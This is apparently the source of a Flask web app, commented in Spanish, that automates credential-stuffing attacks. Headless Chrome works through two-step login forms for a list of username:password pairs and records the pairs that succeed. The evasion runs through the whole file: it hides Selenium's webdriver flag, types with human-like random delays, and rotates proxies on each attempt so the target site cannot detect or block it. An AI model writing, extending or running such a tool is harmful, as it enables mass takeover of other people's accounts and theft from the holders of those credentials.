from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.common.exceptions import TimeoutException, WebDriverException
from selenium.webdriver.common.keys import Keys
import time
import random
import os
import shutil
from datetime import datetime
import threading
from urllib.parse import urlparse, parse_qs

app = Flask(__name__, static_folder='.')
CORS(app)

# ============================
#   FUNCIONES DE PROXY
# ============================

def parse_proxy(proxy_string):
    """Parsea string de proxy formato: ip:port o ip:port:user:pass"""
    try:
        parts = proxy_string.strip().split(':')
        if len(parts) == 4:
            return {
                'host': parts[0],
                'port': parts[1],
                'user': parts[2],
                'pass': parts[3]
            }
        elif len(parts) == 2:
            return {
                'host': parts[0],
                'port': parts[1],
                'user': None,
                'pass': None
            }
    except:
        pass
    return None

def load_proxies_from_text(proxies_text):
    """Carga proxies desde texto enviado por el usuario"""
    proxy_list = []
    if not proxies_text:
        return proxy_list
    
    for line in proxies_text.strip().split('\n'):
        line = line.strip()
        if line and ':' in line and not line.startswith('#'):
            proxy = parse_proxy(line)
            if proxy:
                proxy_list.append(proxy)
    
    return proxy_list

def get_proxy_for_session(proxy_list, index=0):
    """Obtiene un proxy de la lista (rotación circular)"""
    if not proxy_list:
        return None
    proxy_index = index % len(proxy_list)
    return proxy_list[proxy_index]

# ============================
#   MANEJO POR SESSION_ID
# ============================

def create_empty_state():
    return {
        'running': False,
        'progress': 0,
        'total': 0,
        'current': '',
        'proxy_index': 0,
        'current_proxy': None,
        'logs': [],
        'results': {
            'success': 0,
            'failed': 0,
            'valid_credentials': [],
            'failed_credentials': []
        }
    }

sessions = {}
sessions_lock = threading.Lock()


def get_session(sid):
    with sessions_lock:
        if sid not in sessions:
            sessions[sid] = {
                'state': create_empty_state(),
                'thread': None,
                'tester': None,
                'proxy_list': []
            }
        return sessions[sid]


def get_state(sid):
    return get_session(sid)['state']


def add_log(sid, message, log_type='info'):
    state = get_state(sid)
    timestamp = datetime.now().strftime("%H:%M:%S")
    state['logs'].append({
        'time': timestamp,
        'message': message,
        'type': log_type
    })
    if len(state['logs']) > 200:
        state['logs'].pop(0)
    print(f"[{sid}] [{timestamp}] [{log_type.upper()}] {message}")


# ============================
#   CLASE SELENIUM - LOGIN 2 PASOS CON PROXY
# ============================

class SeleniumTester:
    def __init__(self, sid, target_url, headless=True, proxy_info=None):
        self.sid = sid
        self.driver = None
        self.target_url = target_url
        self.headless = headless
        self.proxy_info = proxy_info
        self.initial_url = None

    def setup_driver(self):
        add_log(self.sid, "Iniciando navegador Chrome...", "info")

        options = Options()
        if self.headless:
            options.add_argument('--headless=new')

        # Configurar proxy si está disponible
        if self.proxy_info:
            proxy_host = self.proxy_info['host']
            proxy_port = self.proxy_info['port']
            proxy_user = self.proxy_info.get('user')
            proxy_pass = self.proxy_info.get('pass')
            
            if proxy_user and proxy_pass:
                # Proxy con autenticación
                proxy_string = f"{proxy_user}:{proxy_pass}@{proxy_host}:{proxy_port}"
                options.add_argument(f'--proxy-server=http://{proxy_string}')
                add_log(self.sid, f"🌐 Usando proxy: {proxy_host}:{proxy_port} (auth)", "info")
            else:
                # Proxy sin autenticación
                options.add_argument(f'--proxy-server=http://{proxy_host}:{proxy_port}')
                add_log(self.sid, f"🌐 Usando proxy: {proxy_host}:{proxy_port}", "info")

        options.add_argument('--no-sandbox')
        options.add_argument('--disable-dev-shm-usage')
        options.add_argument('--disable-gpu')
        options.add_argument('--window-size=1920,1080')
        options.add_argument('--disable-blink-features=AutomationControlled')
        options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
        options.add_argument('--ignore-certificate-errors')
        options.add_argument('--ignore-ssl-errors')
        options.add_experimental_option("excludeSwitches", ["enable-automation"])
        options.add_experimental_option('useAutomationExtension', False)

        try:
            chromedriver_path = shutil.which('chromedriver') or '/usr/local/bin/chromedriver'

            if not os.path.exists(chromedriver_path):
                add_log(self.sid, f"❌ ChromeDriver no encontrado: {chromedriver_path}", "error")
                return False

            service = Service(executable_path=chromedriver_path)
            self.driver = webdriver.Chrome(service=service, options=options)
            self.driver.set_page_load_timeout(30)
            self.driver.implicitly_wait(5)

            # Anti-detección
            try:
                self.driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument', {
                    'source': '''
                        Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    '''
                })
            except:
                pass

            add_log(self.sid, "✅ Navegador iniciado", "success")
            return True

        except Exception as e:
            add_log(self.sid, f"❌ Error: {str(e)[:200]}", "error")
            return False

    def wait_and_click_button(self, button_text_keywords=['siguiente', 'next', 'continuar', 'continue'], timeout=10):
        """Busca y hace click en botón con texto específico"""
        try:
            # Buscar por texto en español e inglés
            for keyword in button_text_keywords:
                try:
                    button = WebDriverWait(self.driver, 3).until(
                        EC.element_to_be_clickable((
                            By.XPATH, 
                            f"//button[contains(translate(text(), 'ABCDEFGHIJKLMNOPQRSTUVWXYZ', 'abcdefghijklmnopqrstuvwxyz'), '{keyword}')]"
                        ))
                    )
                    time.sleep(0.5)
                    try:
                        button.click()
                    except:
                        self.driver.execute_script("arguments[0].click();", button)
                    add_log(self.sid, f"✓ Click en botón: {keyword}", "info")
                    return True
                except:
                    continue
            
            # Si no encuentra por texto, buscar botón tipo submit
            try:
                button = self.driver.find_element(By.CSS_SELECTOR, "button[type='submit']")
                if button.is_displayed() and button.is_enabled():
                    button.click()
                    add_log(self.sid, "✓ Click en botón submit", "info")
                    return True
            except:
                pass
                
            return False
        except Exception as e:
            add_log(self.sid, f"⚠ Error click botón: {str(e)[:100]}", "error")
            return False

    def test_credential_two_step(self, username, password):
        """Maneja login de DOS PASOS: 1) Email 2) Password"""
        max_retries = 2
        
        for attempt in range(max_retries):
            if not get_state(self.sid)['running']:
                return False, "Test detenido"

            try:
                if attempt > 0:
                    add_log(self.sid, f"Reintento {attempt + 1}/{max_retries}", "info")
                    time.sleep(2)

                add_log(self.sid, f"→ Probando: {username}", "info")
                
                # Cargar página inicial
                self.driver.get(self.target_url)
                time.sleep(2)
                self.initial_url = self.driver.current_url

                # ============================================
                # PASO 1: INGRESAR EMAIL/USUARIO
                # ============================================
                add_log(self.sid, "Paso 1: Ingresando email...", "info")
                
                # Buscar campo de email/usuario en el primer paso
                email_field = None
                email_selectors = [
                    "input[type='email']",
                    "input[type='text']",
                    "input[name*='email' i]",
                    "input[name*='usuario' i]",
                    "input[name*='user' i]",
                    "input[placeholder*='correo' i]",
                    "input[placeholder*='email' i]",
                    "input[placeholder*='teléfono' i]",
                    "input[placeholder*='celular' i]"
                ]

                for selector in email_selectors:
                    try:
                        field = WebDriverWait(self.driver, 5).until(
                            EC.presence_of_element_located((By.CSS_SELECTOR, selector))
                        )
                        if field.is_displayed() and field.is_enabled():
                            email_field = field
                            add_log(self.sid, f"✓ Campo email encontrado: {selector}", "success")
                            break
                    except:
                        continue

                if not email_field:
                    add_log(self.sid, "❌ No se encontró campo de email", "error")
                    if attempt < max_retries - 1:
                        continue
                    return False, "Campo email no encontrado"

                # Llenar email con tipeo humano
                email_field.click()
                time.sleep(0.2)
                email_field.clear()
                time.sleep(0.3)
                
                for char in username:
                    email_field.send_keys(char)
                    time.sleep(random.uniform(0.05, 0.12))
                
                time.sleep(0.5)
                add_log(self.sid, "✓ Email ingresado", "success")

                # Click en botón "Siguiente" o similar
                if not self.wait_and_click_button(['siguiente', 'continuar', 'next', 'continue']):
                    # Si no hay botón, intentar Enter
                    email_field.send_keys(Keys.RETURN)
                    add_log(self.sid, "✓ Enter presionado", "info")

                # Esperar a que cargue el segundo paso
                time.sleep(2)

                # Verificar si hubo error en el email
                page_source = self.driver.page_source.lower()
                email_errors = [
                    'email o número de celular válido',
                    'correo no válido',
                    'email inválido',
                    'usuario no existe',
                    'invalid email',
                    'user not found'
                ]
                
                for error in email_errors:
                    if error in page_source:
                        add_log(self.sid, f"❌ Error en email: {error}", "error")
                        return False, f"Email inválido: {error}"

                # ============================================
                # PASO 2: INGRESAR CONTRASEÑA
                # ============================================
                add_log(self.sid, "Paso 2: Ingresando contraseña...", "info")

                # Buscar campo de contraseña
                password_field = None
                password_selectors = [
                    "input[type='password']",
                    "input[name*='password' i]",
                    "input[name*='contraseña' i]",
                    "input[placeholder*='contraseña' i]",
                    "input[placeholder*='password' i]"
                ]

                for selector in password_selectors:
                    try:
                        field = WebDriverWait(self.driver, 10).until(
                            EC.presence_of_element_located((By.CSS_SELECTOR, selector))
                        )
                        if field.is_displayed() and field.is_enabled():
                            password_field = field
                            add_log(self.sid, f"✓ Campo password encontrado: {selector}", "success")
                            break
                    except:
                        continue

                if not password_field:
                    add_log(self.sid, "❌ No se encontró campo de contraseña", "error")
                    if attempt < max_retries - 1:
                        continue
                    return False, "Campo contraseña no encontrado"

                # Llenar contraseña con tipeo humano
                password_field.click()
                time.sleep(0.2)
                password_field.clear()
                time.sleep(0.3)
                
                for char in password:
                    password_field.send_keys(char)
                    time.sleep(random.uniform(0.05, 0.12))
                
                time.sleep(0.5)
                add_log(self.sid, "✓ Contraseña ingresada", "success")

                # Click en botón "Iniciar sesión" o similar
                if not self.wait_and_click_button(['iniciar', 'entrar', 'login', 'sign in', 'ingresar']):
                    password_field.send_keys(Keys.RETURN)
                    add_log(self.sid, "✓ Enter presionado", "info")

                # Verificar resultado
                time.sleep(3)
                success, reason = self.check_success()
                
                if success:
                    add_log(self.sid, f"🎯 VÁLIDA: {username}:{password}", "success")
                
                return success, reason

            except Exception as e:
                add_log(self.sid, f"❌ Error: {str(e)[:150]}", "error")
                if attempt < max_retries - 1:
                    continue
                return False, f"Error: {str(e)[:50]}"

        return False, "Máximo de reintentos alcanzado"

    def check_success(self):
        """Verifica si el login fue exitoso"""
        try:
            current_url = self.driver.current_url
            page_source = self.driver.page_source.lower()
            page_title = self.driver.title.lower()

            add_log(self.sid, f"URL inicial: {self.initial_url}", "info")
            add_log(self.sid, f"URL actual: {current_url}", "info")

            # 1. Verificar errores explícitos
            error_keywords = [
                'contraseña incorrecta',
                'credenciales incorrectas',
                'incorrect password',
                'invalid credentials',
                'wrong password',
                'authentication failed',
                'login failed',
                'contraseña debe tener'
            ]

            for keyword in error_keywords:
                if keyword in page_source:
                    add_log(self.sid, f"❌ ERROR: '{keyword}'", "error")
                    return False, f"Error: {keyword}"

            # 2. Verificar elementos de error en DOM
            try:
                error_elements = self.driver.find_elements(
                    By.CSS_SELECTOR,
                    ".error, .alert-danger, .invalid-feedback, [class*='error'], [class*='Error']"
                )
                for elem in error_elements:
                    if elem.is_displayed():
                        error_text = elem.text.strip()
                        if len(error_text) > 5:
                            add_log(self.sid, f"❌ Error DOM: {error_text[:60]}", "error")
                            return False, f"Error: {error_text[:60]}"
            except:
                pass

            # 3. Verificar si el formulario de login sigue visible
            try:
                password_fields = self.driver.find_elements(By.CSS_SELECTOR, "input[type='password']")
                if any(pf.is_displayed() for pf in password_fields):
                    add_log(self.sid, "❌ Formulario login aún visible", "error")
                    return False, "Credenciales incorrectas"
            except:
                pass

            # 4. Verificar cambio de URL positivo
            initial_parsed = urlparse(self.initial_url)
            current_parsed = urlparse(current_url)
            
            url_changed = initial_parsed.path != current_parsed.path
            if url_changed:
                forbidden_paths = ['login', 'signin', 'auth', 'error']
                if not any(fp in current_parsed.path.lower() for fp in forbidden_paths):
                    add_log(self.sid, "✓ URL cambió positivamente", "success")
                    return True, "Login exitoso"

            # 5. Palabras clave de éxito
            success_keywords = [
                'dashboard', 'bienvenido', 'welcome', 'logout',
                'cerrar sesión', 'sign out', 'perfil', 'profile',
                'configuración', 'settings', 'mi cuenta'
            ]
            
            success_count = sum(1 for kw in success_keywords if kw in page_source)
            
            if success_count >= 2:
                add_log(self.sid, f"✅ LOGIN EXITOSO (score: {success_count})", "success")
                return True, "Login exitoso"

            add_log(self.sid, "❌ Login fallido", "error")
            return False, "Credenciales incorrectas"

        except Exception as e:
            add_log(self.sid, f"❌ Error verificando: {str(e)[:100]}", "error")
            return False, f"Error: {str(e)[:50]}"

    def cleanup(self):
        try:
            if self.driver:
                self.driver.quit()
                add_log(self.sid, "Navegador cerrado", "info")
        except Exception as e:
            add_log(self.sid, f"⚠ Error cerrando: {e}", "error")


# ============================
#   HILO DE TEST CON ROTACIÓN DE PROXIES
# ============================

def run_test_thread(sid, target_url, credentials, proxy_list):
    session = get_session(sid)
    state = session['state']

    state['running'] = True
    state['progress'] = 0
    state['total'] = len(credentials)
    state['logs'] = []
    state['proxy_index'] = 0
    state['results'] = {
        'success': 0,
        'failed': 0,
        'valid_credentials': [],
        'failed_credentials': []
    }

    use_proxy = len(proxy_list) > 0
    if use_proxy:
        add_log(sid, f"🌐 {len(proxy_list)} proxies cargados - rotación activada", "info")
    else:
        add_log(sid, "⚠️ Sin proxies - conexión directa", "info")

    try:
        for i, (username, password) in enumerate(credentials):
            if not state['running']:
                add_log(sid, "ℹ Test detenido", "info")
                break

            state['current'] = f"{username}:****"
            state['progress'] = i + 1

            # Seleccionar proxy rotativo
            proxy_info = None
            if use_proxy:
                proxy_info = get_proxy_for_session(proxy_list, i)
                if proxy_info:
                    state['current_proxy'] = f"{proxy_info['host']}:{proxy_info['port']}"

            # Crear instancia con el proxy seleccionado
            tester = SeleniumTester(sid, target_url, headless=True, proxy_info=proxy_info)
            session['tester'] = tester

            if not tester.setup_driver():
                add_log(sid, "❌ No se pudo iniciar navegador", "error")
                state['results']['failed'] += 1
                continue

            # Probar credencial
            success, reason = tester.test_credential_two_step(username, password)

            if success:
                state['results']['success'] += 1
                state['results']['valid_credentials'].append({
                    'username': username,
                    'password': password,
                    'proxy': state.get('current_proxy', 'sin proxy')
                })
                time.sleep(random.uniform(2, 4))
            else:
                state['results']['failed'] += 1
                state['results']['failed_credentials'].append({
                    'username': username,
                    'password': password,
                    'reason': reason
                })
                time.sleep(random.uniform(1, 2))

            # Limpiar después de cada prueba
            tester.cleanup()
            session['tester'] = None

    except Exception as e:
        add_log(sid, f"❌ Error fatal: {str(e)[:200]}", "error")
    finally:
        if session['tester']:
            session['tester'].cleanup()
        session['tester'] = None
        state['running'] = False
        state['current'] = ''
        state['current_proxy'] = None
        add_log(sid, "✓ Test finalizado", "info")


# ============================
#   RUTAS FLASK
# ============================

@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/api/start', methods=['POST'])
def start_test():
    data = request.json or {}
    sid = data.get('session_id', 'default')
    target_url = data.get('target_url', '').strip()
    credentials_text = data.get('credentials', '').strip()
    proxies_text = data.get('proxies', '').strip()

    if not target_url:
        return jsonify({'error': 'URL requerida'}), 400

    # Parsear credenciales
    credentials = []
    for line in credentials_text.splitlines():
        line = line.strip()
        if line and ':' in line and not line.startswith('#'):
            parts = line.split(':', 1)
            if len(parts) == 2:
                credentials.append((parts[0].strip(), parts[1].strip()))

    if not credentials:
        return jsonify({'error': 'No hay credenciales válidas'}), 400

    # Parsear proxies
    proxy_list = load_proxies_from_text(proxies_text)

    session = get_session(sid)
    if session['thread'] and session['thread'].is_alive():
        session['state']['running'] = False
        session['thread'].join(timeout=10)

    session['state'] = create_empty_state()
    session['state']['total'] = len(credentials)
    session['proxy_list'] = proxy_list

    thread = threading.Thread(
        target=run_test_thread, 
        args=(sid, target_url, credentials, proxy_list)
    )
    thread.daemon = False
    session['thread'] = thread
    thread.start()

    return jsonify({
        'message': 'Test iniciado', 
        'total': len(credentials), 
        'session_id': sid,
        'proxies_loaded': len(proxy_list),
        'use_proxy': len(proxy_list) > 0
    })


@app.route('/api/stop', methods=['POST'])
def stop_test():
    data = request.json or {}
    sid = data.get('session_id', 'default')
    session = get_session(sid)
    session['state']['running'] = False
    
    if session['tester']:
        session['tester'].cleanup()
    
    return jsonify({'message': 'Test detenido'})


@app.route('/api/status', methods=['GET'])
def get_status():
    sid = request.args.get('session_id', 'default')
    return jsonify(get_state(sid))


@app.route('/api/clear', methods=['POST'])
def clear_logs():
    data = request.json or {}
    sid = data.get('session_id', 'default')
    state = get_state(sid)
    state['logs'] = []
    state['results'] = create_empty_state()['results']
    return jsonify({'message': 'Logs limpiados'})


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port, debug=False)